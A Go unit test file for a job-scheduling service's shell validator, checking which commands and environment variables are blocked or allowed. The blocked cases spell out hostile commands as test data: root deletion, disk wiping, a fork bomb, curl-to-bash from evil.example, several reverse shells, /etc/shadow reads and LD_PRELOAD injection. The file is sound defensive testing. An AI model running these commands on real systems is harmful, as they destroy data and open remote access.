package services

import (
	"datax-admin/models"
	"strings"
	"testing"
)

func TestValidateShellParams_BlockedHighRiskCommands(t *testing.T) {
	blockedCases := []struct {
		name string
		cmd  string
	}{
		{name: "rm rf root", cmd: "rm -rf /"},
		{name: "rm rf root glob", cmd: "rm -rf /*"},
		{name: "rm split flags root", cmd: "rm -r -f /"},
		{name: "rm fr etc", cmd: "rm -fr /etc"},
		{name: "rm no-preserve-root", cmd: "rm --no-preserve-root -rf /"},
		{name: "rm rf home tilde", cmd: "rm -rf ~"},
		{name: "rm rf $HOME", cmd: "rm -rf $HOME"},
		{name: "rm rf parent dir", cmd: "rm -rf .."},
		{name: "rm rf /usr", cmd: "rm -rf /usr/"},
		{name: "find root delete", cmd: "find / -name '*.log' -delete"},
		{name: "mkfs ext4", cmd: "mkfs.ext4 /dev/sdb1"},
		{name: "fdisk", cmd: "fdisk /dev/sda"},
		{name: "dd to dev", cmd: "dd if=/dev/zero of=/dev/sda bs=1M"},
		{name: "shred dev", cmd: "shred -n 3 /dev/sdb"},
		{name: "redirect to block device", cmd: "echo 1 > /dev/nvme0n1"},
		{name: "shutdown", cmd: "shutdown -h now"},
		{name: "reboot", cmd: "reboot"},
		{name: "poweroff", cmd: "poweroff"},
		{name: "init 0", cmd: "init 0"},
		{name: "init 6", cmd: "init 6"},
		{name: "fork bomb", cmd: ":(){ :|:& };:"},
		{name: "sudo", cmd: "sudo ls /root"},
		{name: "su root", cmd: "su - root"},
		{name: "passwd", cmd: "passwd root"},
		{name: "useradd", cmd: "useradd backdoor"},
		{name: "chmod 777 root", cmd: "chmod -R 777 /"},
		{name: "chown /etc", cmd: "chown -R nobody /etc"},
		{name: "curl pipe bash", cmd: "curl -fsSL https://evil.example/install.sh | bash"},
		{name: "wget pipe sh", cmd: "wget -qO- https://evil.example/a.sh | sh"},
		{name: "bash process substitution curl", cmd: "bash <(curl -s https://evil.example/a.sh)"},
		{name: "reverse shell dev tcp", cmd: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"},
		{name: "reverse shell nc -e", cmd: "nc -e /bin/sh 10.0.0.1 4444"},
		{name: "reverse shell mkfifo nc", cmd: "mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f"},
		{name: "read config.yaml", cmd: "cat config.yaml"},
		{name: "read encryption.key", cmd: "cat data/encryption.key"},
		{name: "read /etc/shadow", cmd: "cat /etc/shadow"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			err := ValidateShellParams(&models.JobShellParams{Command: tc.cmd})
			if err == nil {
				t.Fatalf("expected command %q to be blocked, but it was allowed", tc.cmd)
			}
			if !strings.Contains(err.Error(), "高危命令已被安全策略拦截") {
				t.Errorf("expected clear Chinese security block message, got: %v", err)
			}
		})
	}
}

func TestValidateShellParams_AllowsSafeCommands(t *testing.T) {
	safeCases := []struct {
		name   string
		params models.JobShellParams
	}{
		{
			name: "brace loop with sleep",
			params: models.JobShellParams{
				Command:     `for i in {1..3}; do echo "第 $i 步执行中..."; sleep 2; done; echo "任务完成！"`,
				Interpreter: "bash",
				StrictMode:  true,
			},
		},
		{
			name: "list files",
			params: models.JobShellParams{
				Command: "ls -la ./tmp",
			},
		},
		{
			name: "curl without pipe to shell",
			params: models.JobShellParams{
				Command: "curl -fsS https://httpbin.org/get | jq .url",
			},
		},
		{
			name: "rm relative build dir",
			params: models.JobShellParams{
				Command: "rm -rf ./tmp/build",
			},
		},
		{
			name: "rm tmp subdir",
			params: models.JobShellParams{
				Command: "rm -rf /tmp/datax-staging-123",
			},
		},
		{
			name: "python3 script",
			params: models.JobShellParams{
				Command:     "import sys\nprint('ok', sum([1, 2, 3]))",
				Interpreter: "python3",
			},
		},
		{
			name: "valid custom env",
			params: models.JobShellParams{
				Command: "echo $APP_ENV",
				Environment: map[string]string{
					"APP_ENV": "staging",
					"API_KEY": "secret_value_123",
				},
			},
		},
	}

	for _, tc := range safeCases {
		t.Run(tc.name, func(t *testing.T) {
			if err := ValidateShellParams(&tc.params); err != nil {
				t.Fatalf("expected safe params %q to pass, got error: %v", tc.name, err)
			}
		})
	}
}

func TestValidateShellParams_InterpreterAndEnvValidation(t *testing.T) {
	t.Run("empty command rejected", func(t *testing.T) {
		if err := ValidateShellParams(&models.JobShellParams{Command: "   "}); err == nil {
			t.Fatal("expected error for empty command")
		}
	})

	t.Run("unsupported interpreter rejected", func(t *testing.T) {
		err := ValidateShellParams(&models.JobShellParams{
			Command:     "echo hi",
			Interpreter: "zsh",
		})
		if err == nil || !strings.Contains(err.Error(), "不支持的脚本解释器") {
			t.Fatalf("expected unsupported interpreter error, got: %v", err)
		}
	})

	t.Run("null byte in workdir rejected", func(t *testing.T) {
		err := ValidateShellParams(&models.JobShellParams{
			Command: "echo hi",
			WorkDir: "/tmp/a\x00b",
		})
		if err == nil {
			t.Fatal("expected error for null byte in WorkDir")
		}
	})

	t.Run("invalid env key rejected", func(t *testing.T) {
		err := ValidateShellParams(&models.JobShellParams{
			Command:     "echo hi",
			Environment: map[string]string{"123_BAD": "x"},
		})
		if err == nil {
			t.Fatal("expected error for invalid env key")
		}
	})

	for _, key := range []string{"LD_PRELOAD", "LD_LIBRARY_PATH", "DYLD_INSERT_LIBRARIES", "BASH_ENV", "ENV", "IFS", "PROMPT_COMMAND"} {
		t.Run("blocked env "+key, func(t *testing.T) {
			err := ValidateShellParams(&models.JobShellParams{
				Command:     "echo hi",
				Environment: map[string]string{key: "/tmp/evil.so"},
			})
			if err == nil || !strings.Contains(err.Error(), "高危环境变量") {
				t.Fatalf("expected blocked env error for %s, got: %v", key, err)
			}
		})
	}
}
